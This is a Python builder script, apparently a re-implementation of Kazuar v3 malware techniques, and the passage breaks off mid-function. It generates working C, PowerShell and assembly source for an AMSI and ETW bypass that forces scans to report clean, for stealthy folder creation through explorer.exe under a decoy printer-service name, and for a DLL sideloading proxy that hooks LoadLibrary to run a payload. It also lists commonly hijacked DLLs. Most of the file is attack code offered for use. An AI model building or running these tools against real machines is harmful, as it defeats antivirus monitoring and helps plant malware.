"""
Kazuar v3 Builder — Educational Re-implementation

3 features tu 3 POC goc (TheEnergyStory/r136a1):
  1. ETW & AMSI Bypass        — PatchlessEtwAndAmsiBypass
  2. COM Shell Folder Deploy   — ShellWindowComFolderCreate
  3. LoadLibrary Redirect      — LoadLibraryControlFlowRedirection

Encrypt/Decrypt: import tu kazuar_encrypt module (Huong B)

Su dung:
  python kazuar_builder.py bypass -o output/         [--etw] [--amsi]
  python kazuar_builder.py deploy -o output/          --namespace C:\\ --folder MyDir
  python kazuar_builder.py redirect -o output/        --dll version.dll [--target-exe app.exe]
  python kazuar_builder.py build -i payload.bin -o packed.bin --seed "2337973361" --features bypass,deploy,redirect
  python kazuar_builder.py hijack -i target.exe
"""

import argparse
import os
import struct
import sys

try:
    from kazuar_encrypt import encrypt_payload, decrypt_payload
except ImportError:
    encrypt_payload = None
    decrypt_payload = None


# ===== Feature 1: ETW & AMSI Bypass =====
# Re-implement: PatchlessEtwAndAmsiBypass (hardware breakpoint, VEH, NtContinue)

def generate_etw_amsi_bypass(output_dir: str,
                             enable_etw: bool = True,
                             enable_amsi: bool = True) -> list[str]:
    """Generate C source for patchless ETW & AMSI bypass using hardware breakpoints."""
    os.makedirs(output_dir, exist_ok=True)
    files = []

    # --- global.h ---
    global_h = """#pragma once
#include <windows.h>
#include <stdio.h>
#include <amsi.h>

#pragma comment(lib, "amsi.lib")
#pragma comment(lib, "dbghelp.lib")

typedef NTSTATUS(NTAPI* PFN_NtContinue)(PCONTEXT ContextRecord, BOOLEAN TestAlert);

extern PVOID g_pNtTraceControl;
extern PVOID g_pAmsiScanBuffer;

LPCSTR GetAmsiResultString(AMSI_RESULT eResult);
"""
    path = os.path.join(output_dir, "global.h")
    with open(path, "w") as f:
        f.write(global_h)
    files.append(path)

    # --- main.c ---
    # VEH handler: intercept NtTraceControl (ETW) va AmsiScanBuffer (AMSI)
    # thong qua hardware breakpoint (Dr0/Dr1/Dr7) + NtContinue
    etw_handler = ""
    amsi_handler = ""

    if enable_etw:
        etw_handler = """
    // --- ETW Bypass: skip NtTraceControl ---
    if (ExceptionAddress == g_pNtTraceControl) {
        printf_s("\\t[+] Intercepted NtTraceControl\\n");
        printf_s("\\t\\t[*] Original RSP: %p\\n", (PVOID)context->Rsp);
        printf_s("\\t\\t[*] Original RIP: %p\\n", (PVOID)context->Rip);

        ULONG_PTR returnAddress = *(ULONG_PTR*)context->Rsp;
        context->Rip = returnAddress;
        context->Rsp += 8;

        printf_s("\\t\\t[*] Modified RSP: %p\\n", (PVOID)context->Rsp);
        printf_s("\\t\\t[*] Modified RIP: %p\\n", (PVOID)context->Rip);
        return EXCEPTION_CONTINUE_EXECUTION;
    }
"""

    if enable_amsi:
        amsi_handler = """
    // --- AMSI Bypass: spoof AmsiScanBuffer result ---
    if (ExceptionAddress == g_pAmsiScanBuffer) {
        printf_s("\\t[+] Intercepted AmsiScanBuffer\\n");

        PULONG puAmsiResult = *(PULONG*)(context->Rsp + 48);
        printf_s("\\t\\t[*] Original AMSI_RESULT Value: 0x%x\\n", *puAmsiResult);
        printf_s("\\t\\t[*] Original RSP: %p\\n", (PVOID)context->Rsp);
        printf_s("\\t\\t[*] Original RIP: %p\\n", (PVOID)context->Rip);
        printf_s("\\t\\t[*] Original RAX: %p\\n", (PVOID)context->Rax);

        *puAmsiResult = AMSI_RESULT_CLEAN;
        ULONG_PTR returnAddress = *(ULONG_PTR*)context->Rsp;
        context->Rip = returnAddress;
        context->Rsp += 8;
        context->Rax = S_OK;

        printf_s("\\t\\t[*] Adjusted AMSI_RESULT Value: 0x%x\\n", *puAmsiResult);
        printf_s("\\t\\t[*] Modified RSP: %p\\n", (PVOID)context->Rsp);
        printf_s("\\t\\t[*] Modified RIP: %p\\n", (PVOID)context->Rip);
        printf_s("\\t\\t[*] Modified RAX: %p\\n", (PVOID)context->Rax);
        return EXCEPTION_CONTINUE_EXECUTION;
    }
"""

    # Dr7 flags: bit 0 = Dr0 (ETW), bit 2 = Dr1 (AMSI)
    dr7_setup = ""
    if enable_etw:
        dr7_setup += """
        printf_s("[*] Get address of NtTraceControl\\n");
        g_pNtTraceControl = GetProcAddress(hNtDll, "NtTraceControl");
        if (!g_pNtTraceControl) { printf_s("\\t[-] Failed\\n"); return 1; }
        printf_s("\\t[+] NtTraceControl address: %p\\n", g_pNtTraceControl);

        contextThread.Dr0 = (ULONG_PTR)g_pNtTraceControl;
        contextThread.Dr7 |= 0x1;
"""
    if enable_amsi:
        dr7_setup += """
        printf_s("[*] Get address of AmsiScanBuffer\\n");
        hAmsiDll = LoadLibraryA("amsi.dll");
        if (!hAmsiDll) { printf_s("\\t[-] Failed to load amsi.dll\\n"); return 1; }
        g_pAmsiScanBuffer = GetProcAddress(hAmsiDll, "AmsiScanBuffer");
        if (!g_pAmsiScanBuffer) { printf_s("\\t[-] Failed\\n"); return 1; }
        printf_s("\\t[+] AmsiScanBuffer address: %p\\n", g_pAmsiScanBuffer);

        contextThread.Dr1 = (ULONG_PTR)g_pAmsiScanBuffer;
        contextThread.Dr7 |= 0x4;
"""

    main_c = f"""#include "global.h"

PVOID g_pNtTraceControl = NULL;
PVOID g_pAmsiScanBuffer = NULL;

// Vectored Exception Handler — hardware breakpoint intercept
ULONG Handler(PEXCEPTION_POINTERS exception_ptr) {{
    if (exception_ptr->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    PVOID ExceptionAddress = exception_ptr->ExceptionRecord->ExceptionAddress;
    PCONTEXT context = exception_ptr->ContextRecord;
{etw_handler}{amsi_handler}
    return EXCEPTION_CONTINUE_SEARCH;
}}

LPCSTR GetAmsiResultString(AMSI_RESULT eResult) {{
    if (eResult == AMSI_RESULT_CLEAN) return "AMSI_RESULT_CLEAN";
    if (eResult == AMSI_RESULT_NOT_DETECTED) return "AMSI_RESULT_NOT_DETECTED";
    if (eResult >= AMSI_RESULT_BLOCKED_BY_ADMIN_START && eResult <= AMSI_RESULT_BLOCKED_BY_ADMIN_END)
        return "AMSI_RESULT_BLOCKED_BY_ADMIN";
    if (eResult >= AMSI_RESULT_DETECTED) return "AMSI_RESULT_DETECTED";
    return "UNKNOWN";
}}

int main(int argc, char* argv[]) {{
    HMODULE hNtDll = GetModuleHandleA("ntdll.dll");
    HMODULE hAmsiDll = NULL;

    // 1. Register VEH
    printf_s("[*] Register vectored exception handler\\n");
    PVOID pHandler = AddVectoredExceptionHandler(1, (PVECTORED_EXCEPTION_HANDLER)Handler);
    if (!pHandler) {{ printf_s("\\t[-] Failed: %lu\\n", GetLastError()); return 1; }}
    printf_s("\\t[+] Handler address: %p\\n", pHandler);

    // 2. Get thread context (debug registers)
    CONTEXT contextThread = {{ .ContextFlags = CONTEXT_DEBUG_REGISTERS }};
    GetThreadContext(GetCurrentThread(), &contextThread);
    contextThread.Dr0 = 0; contextThread.Dr1 = 0; contextThread.Dr7 = 0;

    // 3. Set hardware breakpoints
{dr7_setup}
    // 4. Activate via NtContinue
    PFN_NtContinue pfnNtContinue = (PFN_NtContinue)GetProcAddress(hNtDll, "NtContinue");
    if (!pfnNtContinue) {{ printf_s("\\t[-] NtContinue not found\\n"); return 1; }}

    printf_s("[*] Activate hardware breakpoints (Dr7: %p)\\n", (PVOID)contextThread.Dr7);
    pfnNtContinue(&contextThread, FALSE);

    // 5. Test: scan EICAR string
    printf_s("[*] Simulate ETW and AMSI activity\\n");
    HAMSICONTEXT hAmsiContext;
    AMSI_RESULT amsiResult;
    if (SUCCEEDED(AmsiInitialize(L"TestApp", &hAmsiContext))) {{
        LPCSTR szEicar = "X5O!P%@AP[4\\\\PZX54(P^)7CC)7}}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        HRESULT hr = AmsiScanBuffer(hAmsiContext, (PVOID)szEicar, (ULONG)strlen(szEicar),
                                     L"Test", NULL, &amsiResult);
        if (SUCCEEDED(hr))
            printf_s("\\t[+] AMSI result: 0x%08X (%s)\\n", (DWORD)amsiResult, GetAmsiResultString(amsiResult));
        AmsiUninitialize(hAmsiContext);
    }}

    if (hAmsiDll) FreeLibrary(hAmsiDll);
    return 0;
}}
"""

    path = os.path.join(output_dir, "main.c")
    with open(path, "w") as f:
        f.write(main_c)
    files.append(path)

    print(f"  [+] ETW/AMSI bypass: {len(files)} files")
    print(f"      ETW:  {'ON' if enable_etw else 'OFF'}")
    print(f"      AMSI: {'ON' if enable_amsi else 'OFF'}")
    print(f"      Compile: cl main.c /Fe:bypass.exe")
    return files


# ===== Feature 2: COM Shell Folder Deploy =====
# Re-implement: ShellWindowComFolderCreate (IShellWindows -> explorer.exe)

def generate_com_folder_deploy(output_dir: str,
                               namespace_path: str = "C:\\",
                               folder_name: str = "HPPrinterService",
                               generate_ps1: bool = True) -> list[str]:
    """Generate C source + PS1 for COM-based folder creation via explorer.exe."""
    os.makedirs(output_dir, exist_ok=True)
    files = []

    # --- C source: COM folder creation ---
    # Flow: CoCreateInstance(ShellWindows) -> Item(0) -> .Document -> .Application
    #       -> .NameSpace(path) -> .NewFolder(name)
    main_c = f"""// COM Shell Folder Creation — Kazuar v3 POC Re-implementation
// Goc: ShellWindowComFolderCreate (TheEnergyStory)
// Compile: cl main.c /Fe:com_deploy.exe ole32.lib oleaut32.lib

#include <windows.h>
#include <stdio.h>
#include <shlobj.h>

// IShellWindows CLSID & IID
static const CLSID CLSID_ShellWindows_POC = {{
    0x9BA05972, 0xF6A8, 0x11CF, {{0xA4, 0x42, 0x00, 0xA0, 0xC9, 0x0A, 0x8F, 0x39}} }};
static const IID IID_IShellWindows_POC = {{
    0x85CB6900, 0x4D95, 0x11CF, {{0x96, 0x0C, 0x00, 0x80, 0xC7, 0xF4, 0xEE, 0x85}} }};

// Helper: Invoke a COM method by name
static HRESULT InvokeByName(IDispatch* pDisp, LPCOLESTR szMethod, WORD wFlags,
                            DISPPARAMS* dp, VARIANT* pResult) {{
    DISPID dispid;
    OLECHAR* name = (OLECHAR*)szMethod;
    HRESULT hr = pDisp->lpVtbl->GetIDsOfNames(pDisp, &IID_NULL, &name, 1,
                                                LOCALE_USER_DEFAULT, &dispid);
    if (FAILED(hr)) return hr;
    return pDisp->lpVtbl->Invoke(pDisp, dispid, &IID_NULL, LOCALE_USER_DEFAULT,
                                  wFlags, dp, pResult, NULL, NULL);
}}

int main(int argc, char* argv[]) {{
    WCHAR wNamespace[MAX_PATH] = L"{namespace_path.replace(chr(92), chr(92)*2)}";
    WCHAR wFolderName[MAX_PATH] = L"{folder_name}";

    if (argc >= 3) {{
        SIZE_T out;
        mbstowcs_s(&out, wNamespace, MAX_PATH, argv[1], _TRUNCATE);
        mbstowcs_s(&out, wFolderName, MAX_PATH, argv[2], _TRUNCATE);
    }}

    HRESULT hr;
    IShellWindows* pSW = NULL;
    VARIANT vExp, vDoc, vApp, vFolder;
    VariantInit(&vExp); VariantInit(&vDoc);
    VariantInit(&vApp); VariantInit(&vFolder);

    CoInitialize(NULL);

    // Step 1: Create ShellWindows instance
    printf_s("1. Create ShellWindows instance\\n");
    hr = CoCreateInstance(&CLSID_ShellWindows_POC, NULL, CLSCTX_LOCAL_SERVER,
                          &IID_IShellWindows_POC, (LPVOID*)&pSW);
    if (FAILED(hr)) goto done;

    // Step 2: Get first Explorer window — Item(0)
    printf_s("2. Call IShellWindows::Item(0)\\n");
    {{ VARIANT vIdx; vIdx.vt = VT_I4; vIdx.lVal = 0;
      DISPPARAMS p = {{ &vIdx, NULL, 1, 0 }};
      hr = InvokeByName((IDispatch*)pSW, L"Item", DISPATCH_METHOD, &p, &vExp);
    }}
    if (FAILED(hr) || vExp.vt != VT_DISPATCH) goto done;

    // Step 3: Get .Document property
    printf_s("3. Get .Document property\\n");
    {{ DISPPARAMS p = {{ NULL, NULL, 0, 0 }};
      hr = InvokeByName(vExp.pdispVal, L"Document", DISPATCH_PROPERTYGET, &p, &vDoc);
    }}
    if (FAILED(hr) || vDoc.vt != VT_DISPATCH) goto done;

    // Step 4: Get .Application property
    printf_s("4. Get .Application property\\n");
    {{ DISPPARAMS p = {{ NULL, NULL, 0, 0 }};
      hr = InvokeByName(vDoc.pdispVal, L"Application", DISPATCH_PROPERTYGET, &p, &vApp);
    }}
    if (FAILED(hr) || vApp.vt != VT_DISPATCH) goto done;

    // Step 5: Call NameSpace(path)
    printf_s("5. Call NameSpace()\\n");
    {{ VARIANT vPath; vPath.vt = VT_BSTR; vPath.bstrVal = SysAllocString(wNamespace);
      DISPPARAMS p = {{ &vPath, NULL, 1, 0 }};
      hr = InvokeByName(vApp.pdispVal, L"NameSpace", DISPATCH_METHOD, &p, &vFolder);
      SysFreeString(vPath.bstrVal);
    }}
    if (FAILED(hr) || vFolder.vt != VT_DISPATCH) goto done;

    // Step 6: Call NewFolder(name) — creates folder via explorer.exe
    printf_s("6. Call NewFolder()\\n");
    {{ VARIANT vName; vName.vt = VT_BSTR; vName.bstrVal = SysAllocString(wFolderName);
      DISPPARAMS p = {{ &vName, NULL, 1, 0 }};
      hr = InvokeByName(vFolder.pdispVal, L"NewFolder", DISPATCH_METHOD, &p, NULL);
      SysFreeString(vName.bstrVal);
    }}

done:
    if (SUCCEEDED(hr)) printf_s("[+] Directory created via COM Shell (explorer.exe context)\\n");
    else printf_s("[-] Error: 0x%08X\\n", hr);

    VariantClear(&vFolder); VariantClear(&vApp);
    VariantClear(&vDoc); VariantClear(&vExp);
    if (pSW) pSW->lpVtbl->Release(pSW);
    CoUninitialize();
    return SUCCEEDED(hr) ? 0 : 1;
}}
"""

    path = os.path.join(output_dir, "com_deploy.c")
    with open(path, "w") as f:
        f.write(main_c)
    files.append(path)

    # --- PS1 wrapper script ---
    if generate_ps1:
        ps1 = f"""# COM Shell Folder Deploy — PowerShell wrapper
# Goc: ShellWindowComFolderCreate POC (Kazuar v3)
# Dung Shell.Application COM de tao folder qua explorer.exe context

$namespacePath = "{namespace_path}"
$folderName = "{folder_name}"

try {{
    $shell = New-Object -ComObject Shell.Application
    $parentPath = $namespacePath
    $ns = $shell.Namespace($parentPath)
    if ($ns) {{
        $ns.NewFolder($folderName)
        Write-Host "[+] Folder created via IShellDispatch -> explorer.exe"
        Write-Host "    Path: $parentPath\\$folderName"
    }} else {{
        Write-Host "[-] Namespace not found: $parentPath"
    }}
}} catch {{
    Write-Host "[-] COM Shell failed: $_"
}}
"""
        path = os.path.join(output_dir, "deploy_com.ps1")
        with open(path, "w", encoding="utf-8") as f:
            f.write(ps1)
        files.append(path)

    print(f"  [+] COM folder deploy: {len(files)} files")
    print(f"      Namespace: {namespace_path}")
    print(f"      Folder:    {folder_name}")
    print(f"      Compile C: cl com_deploy.c /Fe:com_deploy.exe ole32.lib oleaut32.lib")
    return files


# ===== Feature 3: LoadLibrary Control Flow Redirection =====
# Re-implement: LoadLibraryControlFlowRedirection (DLL sideloading + hook)

def generate_loadlibrary_redirect(output_dir: str,
                                  dll_name: str = "version.dll",
                                  target_exe: str = None) -> list[str]:
    """Generate C source for DLL that redirects LoadLibrary control flow."""
    os.makedirs(output_dir, exist_ok=True)
    files = []
    dll_base = os.path.splitext(dll_name)[0]

    # Known exports for common DLLs (for proxy forwarding)
    export_map = {
        "version.dll": [
            "GetFileVersionInfoA", "GetFileVersionInfoByHandle",
            "GetFileVersionInfoExA", "GetFileVersionInfoExW",
            "GetFileVersionInfoSizeA", "GetFileVersionInfoSizeExA",
            "GetFileVersionInfoSizeExW", "GetFileVersionInfoSizeW",
            "GetFileVersionInfoW", "VerFindFileA", "VerFindFileW",
            "VerInstallFileA", "VerInstallFileW", "VerLanguageNameA",
            "VerLanguageNameW", "VerQueryValueA", "VerQueryValueW",
        ],
        "winmm.dll": [
            "PlaySoundA", "PlaySoundW", "timeGetTime",
            "timeBeginPeriod", "timeEndPeriod",
        ],
        "dbghelp.dll": [
            "MiniDumpWriteDump", "SymInitialize", "SymCleanup",
            "SymFromAddr", "StackWalk64",
        ],
    }

    # If target_exe provided, parse its imports to get real export list
    if target_exe and os.path.isfile(target_exe):
        try:
            pe_info = analyze_pe_imports(target_exe)
            for imp_dll, funcs in pe_info["import_details"].items():
                if imp_dll.lower() == dll_name.lower() and funcs:
                    export_map[dll_name.lower()] = funcs
                    break
        except Exception:
            pass

    exports = export_map.get(dll_name.lower(), ["DummyExport"])

    # --- global.h ---
    global_h = f"""#pragma once
#include <windows.h>
#include <stdio.h>
#include <dbghelp.h>

#pragma comment(lib, "dbghelp.lib")

#define HOOK_SIZE 13  // MOV R10, addr (2) + addr (8) + CALL R10 (3)

extern LPVOID  g_lpSavedBytes;
extern UINT_PTR g_pReturnLoadLibrary;
extern UINT_PTR g_pTargetAddress;
extern UINT_PTR g_pNearTargetAddress;

void DebugLog(LPCSTR msg);
void TargetFunction(void);
UINT_PTR SearchTargetAddress(LPCVOID lpStartAddress);
UINT_PTR GetLoadLibraryReturnAddress(void);
LPVOID   SaveOriginalBytes(LPCVOID lpAddress, SIZE_T cbSize);
BOOL     HookAtAddress(LPVOID lpAddressToPatch, LPVOID pTargetAddress);
BOOL     UnhookAtAddress(LPCVOID lpSavedBytes, LPVOID lpAddressToPatch, SIZE_T cbSize);
void     MainRedirectTargetFunction(void);
"""

    path = os.path.join(output_dir, "global.h")
    with open(path, "w") as f:
        f.write(global_h)
    files.append(path)

    # --- main.c (DllMain) ---
    pragma_exports = "\n".join(
        f'#pragma comment(linker, "/export:{func}={dll_base}_orig.{func}")'
        for func in exports
    )

    main_c = f"""#include "global.h"

// Forward exports to original DLL ({dll_base}_orig.dll)
{pragma_exports}

LPVOID  g_lpSavedBytes = NULL;
UINT_PTR g_pReturnLoadLibrary = 0;
UINT_PTR g_pTargetAddress = 0;
UINT_PTR g_pNearTargetAddress;

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {{
    if (fdwReason == DLL_PROCESS_ATTACH) {{
        // Step 1: Get address near target (via TargetFunction)
        DebugLog("1. Get address near target address");
        TargetFunction();

        // Step 2: Search for target address (opcode 0x50 0x56 = PUSH RAX, PUSH RSI)
        DebugLog("2. Search for target address");
        g_pTargetAddress = SearchTargetAddress(g_pNearTargetAddress);
        if (!g_pTargetAddress) {{
            DebugLog("[-] Failed to find target address");
            return FALSE;
        }}

        // Step 3: Walk stack to find LoadLibrary return address
        DebugLog("3. Get return address of LoadLibrary call");
        g_pReturnLoadLibrary = GetLoadLibraryReturnAddress();
        if (!g_pReturnLoadLibrary) {{
            DebugLog("[-] Failed to get LoadLibrary return address");
            return FALSE;
        }}

        // Step 4: Save original bytes at hook point
        DebugLog("4. Save original bytes at return address");
        g_lpSavedBytes = SaveOriginalBytes(g_pReturnLoadLibrary, HOOK_SIZE);
        if (!g_lpSavedBytes) {{
            DebugLog("[-] Failed to save original bytes");
            return FALSE;
        }}

        // Step 5: Patch with MOV R10, target; CALL R10
        DebugLog("5. Hook bytes at return address");
        if (!HookAtAddress((LPVOID)g_pReturnLoadLibrary, (LPVOID)g_pTargetAddress)) {{
            DebugLog("[-] Failed to hook");
            return FALSE;
        }}

        // When LoadLibrary returns, control jumps to TargetFunction
        // which calls UnhookAtAddress() then MainRedirectTargetFunction()
    }}
    return TRUE;
}}
"""

    path = os.path.join(output_dir, "main.c")
    with open(path, "w") as f:
        f.write(main_c)
    files.append(path)

    # --- core.c (helper functions) ---
    core_c = """#include "global.h"

void DebugLog(LPCSTR msg) {
    OutputDebugStringA("[KZ3-Redirect] ");
    OutputDebugStringA(msg);
    OutputDebugStringA("\\n");
}

// --- Stack walk to find LoadLibrary return address ---

typedef PVOID(__stdcall* PSYM_FUNC_TABLE_ACCESS64)(HANDLE, DWORD64);
typedef DWORD64(__stdcall* PSYM_GET_MODULE_BASE64)(HANDLE, DWORD64);

UINT_PTR GetLoadLibraryReturnAddress(void) {
    UINT_PTR result = 0;
    LPCSTR szLoadLibraries[] = { "LoadLibraryA", "LoadLibraryW",
                                  "LoadLibraryExA", "LoadLibraryExW" };

    HMODULE hDbgHelp = LoadLibraryA("dbghelp.dll");
    if (!hDbgHelp) return 0;

    PSYM_FUNC_TABLE_ACCESS64 pSymFTA = (PSYM_FUNC_TABLE_ACCESS64)
        GetProcAddress(hDbgHelp, "SymFunctionTableAccess64");
    PSYM_GET_MODULE_BASE64 pSymGMB = (PSYM_GET_MODULE_BASE64)
        GetProcAddress(hDbgHelp, "SymGetModuleBase64");
    if (!pSymFTA || !pSymGMB) return 0;

    HANDLE hProcess = GetCurrentProcess();
    CONTEXT context = { 0 };
    context.ContextFlags = CONTEXT_FULL;
    RtlCaptureContext(&context);

    if (!SymInitialize(hProcess, NULL, TRUE)) return 0;

    STACKFRAME64 sf = { 0 };
    sf.AddrPC.Offset    = context.Rip;  sf.AddrPC.Mode    = AddrModeFlat;
    sf.AddrFrame.Offset = context.Rsp;  sf.AddrFrame.Mode = AddrModeFlat;
    sf.AddrStack.Offset = context.Rsp;  sf.AddrStack.Mode = AddrModeFlat;

    DebugLog("[*] Walking stack...");
    while (StackWalk64(IMAGE_FILE_MACHINE_AMD64, hProcess, GetCurrentThread(),
                       &sf, &context, NULL, (void*)pSymFTA, (void*)pSymGMB, NULL)) {
        if (sf.AddrPC.Offset == 0) break;

        CHAR buffer[sizeof(SYMBOL_INFO) + 256];
        PSYMBOL_INFO pSym = (PSYMBOL_INFO)buffer;
        pSym->SizeOfStruct = sizeof(SYMBOL_INFO);
        pSym->MaxNameLen = 255;

        DWORD64 displacement = 0;
        LPCSTR symbolName = "<Unknown>";
        if (SymFromAddr(hProcess, sf.AddrPC.Offset, &displacement, pSym))
            symbolName = pSym->Name;

        if (result) break;

        for (int i = 0; i < 4; i++) {
            if (strcmp(symbolName, szLoadLibraries[i]) == 0) {
                DebugLog("[+] Found LoadLibrary return address");
                result = sf.AddrReturn.Offset;
                break;
            }
        }
    }

    SymCleanup(hProcess);
    return result;
}

// --- Search for target opcode (0x50 0x56 = PUSH RAX, PUSH RSI) ---

UINT_PTR SearchTargetAddress(LPCVOID lpStartAddress) {
    BYTE buf[32];
    if (memcpy_s(buf, sizeof(buf), lpStartAddress, sizeof(buf)) != 0)
        return 0;

    UINT_PTR addr = (UINT_PTR)lpStartAddress;
    for (SIZE_T i = 0; i < sizeof(buf) - 1; i++) {
        if (buf[i] == 0x50 && buf[i + 1] == 0x56) {
            DebugLog("[+] Signature 0x50 0x56 found");
            return addr;
        }
        addr++;
    }
    DebugLog("[-] Opcode not found");
    return 0;
}

// --- Save/restore original bytes ---

LPVOID SaveOriginalBytes(LPCVOID lpAddress, SIZE_T cbSize) {
    LPVOID buf = malloc(cbSize);
    if (!buf) return NULL;

    DWORD dwOldProtect;
    if (!VirtualProtect(buf, cbSize, PAGE_EXECUTE_READWRITE, &dwOldProtect)) {
        free(buf);
        return NULL;
    }

    if (memcpy_s(buf, cbSize, lpAddress, cbSize) != 0) {
        VirtualProtect(buf, cbSize, dwOldProtect, &dwOldProtect);
        free(buf);
        return NULL;
    }

    VirtualProtect(buf, cbSize, dwOldProtect, &dwOldProtect);
    DebugLog("[+] Saved original bytes");
    return buf;
}

// --- Hook: MOV R10, target_addr; CALL R10 (13 bytes) ---

BOOL HookAtAddress(LPVOID lpAddr, LPVOID pTarget) {
    DWORD dwOldProtect;
    if (!VirtualProtect(lpAddr, HOOK_SIZE, PAGE_EXECUTE_READWRITE, &dwOldProtect))
        return FALSE;

    // MOV R10, imm64
    *(WORD*)((UINT_PTR)lpAddr) = 0xBA49;
    *(UINT_PTR*)((UINT_PTR)lpAddr + 2) = (UINT_PTR)pTarget;
    // CALL R10
    *(BYTE*)((UINT_PTR)lpAddr + 10) = 0x41;
    *(BYTE*)((UINT_PTR)lpAddr + 11) = 0xFF;
    *(BYTE*)((UINT_PTR)lpAddr + 12) = 0xD2;

    DWORD dwDummy;
    VirtualProtect(lpAddr, HOOK_SIZE, dwOldProtect, &dwDummy);
    DebugLog("[+] Hooked at target address");
    return TRUE;
}

BOOL UnhookAtAddress(LPCVOID lpSaved, LPVOID lpAddr, SIZE_T cbSize) {
    DWORD dwOldProtect, dwDummy;
    if (!VirtualProtect(lpAddr, cbSize, PAGE_EXECUTE_READWRITE, &dwOldProtect))
        return FALSE;

    errno_t err = memcpy_s(lpAddr, cbSize, lpSaved, cbSize);
    VirtualProtect(lpAddr, cbSize, dwOldProtect, &dwDummy);

    if (err == 0) DebugLog("[+] Restored original bytes");
    return err == 0;
}

void MainRedirectTargetFunction(void) {
    // Unhook first, then execute payload
    DebugLog("6. Unhook at return address");
    UnhookAtAddress(g_lpSavedBytes, (LPVOID)g_pReturnLoadLibrary, HOOK_SIZE);

    DebugLog("[!] Control flow redirected — executing payload");
    // TODO: from kazuar_encrypt import decrypt -> load payload here
}
"""

    path = os.path.join(output_dir, "core.c")
    with open(path, "w") as f:
        f.write(core_c)
    files.append(path)

    # --- target.asm (TargetFunction that sets g_pNearTargetAddress) ---
    target_asm = """; TargetFunction — set near-target address for opcode search
; Compile: ml64 /c target.asm

EXTERN g_pNearTargetAddress:QWORD
EXTERN MainRedirectTargetFunction:PROC
EXTERN UnhookAtAddress:PROC

.code

TargetFunction PROC
    lea rax, target_label
    mov g_pNearTargetAddress, rax
    ret

target_label:
    ; Control lands here after LoadLibrary hook triggers
    push rax              ; 0x50 — search signature
    push rsi              ; 0x56 — search signature
    sub rsp, 28h
    call MainRedirectTargetFunction
    add rsp, 28h
    pop rsi
    pop rax
    ret
TargetFunction ENDP

END
"""

    path = os.path.join(output_dir, "target.asm")
    with open(path, "w") as f:
        f.write(target_asm)
    files.append(path)

    print(f"  [+] LoadLibrary redirect: {len(files)} files")
    print(f"      Proxy DLL: {dll_name} -> {dll_base}_orig.dll")
    print(f"      Exports forwarded: {len(exports)}")
    print(f"      Compile: cl /LD main.c core.c /Fe:{dll_name} /link target.obj dbghelp.lib")
    if target_exe:
        print(f"      Target EXE: {target_exe}")
    return files


# ===== PE Import Analysis (for Feature 3) =====

KNOWN_DLLS = {
    "kernel32.dll", "kernelbase.dll", "ntdll.dll",
    "advapi32.dll", "clbcatq.dll", "combase.dll",
    "comdlg32.dll", "gdi32.dll", "gdiplus.dll",
    "imm32.dll", "msctf.dll", "msvcrt.dll",
    "ole32.dll", "oleaut32.dll", "rpcrt4.dll",
    "sechost.dll", "setupapi.dll", "shell32.dll",
    "shcore.dll", "shlwapi.dll", "user32.dll",
    "ws2_32.dll",
}

COMMONLY_HIJACKED = {
    "version.dll", "winmm.dll", "dbghelp.dll",
    "dwmapi.dll", "cryptsp.dll", "cryptbase.dll",
    "profapi.dll", "sspicli.dll", "wintrust.dll",
    "userenv.dll", "mpr.dll", "msimg32.dll",
}


def analyze_pe_imports(filepath: str) -> dict:
    """Minimal PE parser — extract import table."""
    with open(filepath, "rb") as f:
        data = f.read()

    if data[:2] != b"MZ":
        raise ValueError("Not a valid PE file")

    pe_offset = struct.unpack_from("<I", data, 0x3C)[0]
    if data[pe_offset:pe_offset+4] != b"PE\x00\x00":
        raise ValueError("Missing PE signature")

    machine = struct.unpack_from("<H", data, pe_offset + 4)[0]
    is_64bit = machine == 0x8664
    characteristics = struct.unpack_from("<H", data, pe_offset + 22)[0]
    is_dll = bool(characteristics & 0x2000)

    opt_offset = pe_offset + 24
    opt_magic = struct.unpack_from("<H", data, opt_offset)[0]

    if opt_magic == 0x20b:  # PE32+
        import_rva = struct.unpack_from("<I", data, opt_offset + 120)[0]
        num_rva = struct.unpack_from("<I", data, opt_offset + 108)[0]
        sec_size = struct.unpack_from("<I", data, opt_offset + 148)[0] if num_rva > 4 else 0
        sections_offset = opt_offset + 240
    else:  # PE32
        import_rva = struct.unpack_from("<I", data, opt_offset + 104)[0]
        num_rva = struct.unpack_from("<I", data, opt_offset + 92)[0]
        sec_size = struct.unpack_from("<I", data, opt_offset + 132)[0] if num_rva > 4 else 0
        sections_offset = opt_offset + 224

    num_sections = struct.unpack_from("<H", data, pe_offset + 6)[0]
    sections = []
    for i in range(num_sections):
        s_off = sections_offset + i * 40
        s_vaddr = struct.unpack_from("<I", data, s_off + 12)[0]
        s_vsize = struct.unpack_from("<I", data, s_off + 8)[0]
        s_rawptr = struct.unpack_from("<I", data, s_off + 20)[0]
        sections.append((s_vaddr, s_vsize, s_rawptr))

    def rva_to_offset(rva):
        for s_vaddr, s_vsize, s_rawptr in sections:
            if s_vaddr <= rva < s_vaddr + s_vsize:
                return rva - s_vaddr + s_rawptr
        return None

    imports = []
    import_details = {}
    if import_rva > 0:
        imp_offset = rva_to_offset(import_rva)
        if imp_offset:
            idx = 0
            while True:
                entry_off = imp_offset + idx * 20
                if entry_off + 20 > len(data):
                    break
                name_rva = struct.unpack_from("<I", data, entry_off + 12)[0]
                if name_rva == 0:
                    break
                name_offset = rva_to_offset(name_rva)
                if name_offset and name_offset < len(data):
                    end = data.index(b"\x00", name_offset)
                    dll_n = data[name_offset:end].decode("ascii", errors="replace")
                    imports.append(dll_n)

                    ilt_rva = struct.unpack_from("<I", data, entry_off)[0]
                    functions = []
                    if ilt_rva > 0:
                        ilt_off = rva_to_offset(ilt_rva)
                        if ilt_off:
                            f_idx = 0
                            entry_size = 8 if is_64bit else 4
                            while True:
                                f_off = ilt_off + f_idx * entry_size
                                if f_off + entry_size > len(data):
                                    break
                                thunk = struct.unpack_from(
                                    "<Q" if is_64bit else "<I", data, f_off)[0]
                                if thunk == 0:
                                    break
                                ordinal_flag = 1 << (63 if is_64bit else 31)
                                if thunk & ordinal_flag:
                                    functions.append(f"Ordinal_{thunk & 0xFFFF}")
                                else:
                                    hint_off = rva_to_offset(thunk & 0x7FFFFFFF)
                                    if hint_off and hint_off + 2 < len(data):
                                        try:
                                            fname_end = data.index(b"\x00", hint_off + 2)
